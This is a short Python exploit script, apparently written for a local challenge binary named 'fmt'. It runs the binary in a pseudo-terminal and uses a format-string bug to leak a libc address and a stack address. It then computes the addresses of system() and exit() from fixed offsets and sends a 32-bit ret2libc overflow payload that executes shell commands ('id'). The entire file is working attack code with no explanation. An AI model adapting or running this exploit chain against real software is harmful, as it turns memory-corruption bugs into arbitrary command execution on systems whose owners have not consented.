#!/usr/bin/env python3
import os, pty, subprocess, struct, time, select, sys, re, tty
FMT=b"%2$p|%6$p\n"
SYSTEM_OFF=0x53d20; EXIT_OFF=0x402f0; STDIN_OFF=0x2365a0
p32=lambda x:struct.pack("<I",x)
def read_for(fd,t=1.5):
    b=b"";end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.2)
        if r:
            try:d=os.read(fd,4096)
            except OSError:break
            if not d:break
            b+=d
    return b
master,slave=pty.openpty(); tty.setraw(slave)
p=subprocess.Popen(["./fmt"],stdin=slave,stdout=slave,stderr=slave,preexec_fn=os.setsid)
os.close(slave)
print("p1",read_for(master,1.0))
os.write(master,FMT)
b=read_for(master,1.0); print("p2",b, "alive",p.poll())
m=re.search(rb"0x[0-9a-f]+\|0x[0-9a-f]+",b); a,b2=m.group(0).split(b"|")
libc=int(a,16)-STDIN_OFF; stack=int(b2,16); bufaddr=stack-0x5c
system=libc+SYSTEM_OFF; exit_=libc+EXIT_OFF
payload=b"A"*112+p32(system)+p32(exit_)+p32(bufaddr+128)+b"id; echo MARK$((2+2))\x00"
print("sys=%x buf=%x target=%x"%(system,bufaddr,bufaddr+128))
os.write(master,payload+b"\n")
time.sleep(0.5); print("alive after payload",p.poll())
out=read_for(master,2.0); print("OUT",repr(out))
print("alive",p.poll())
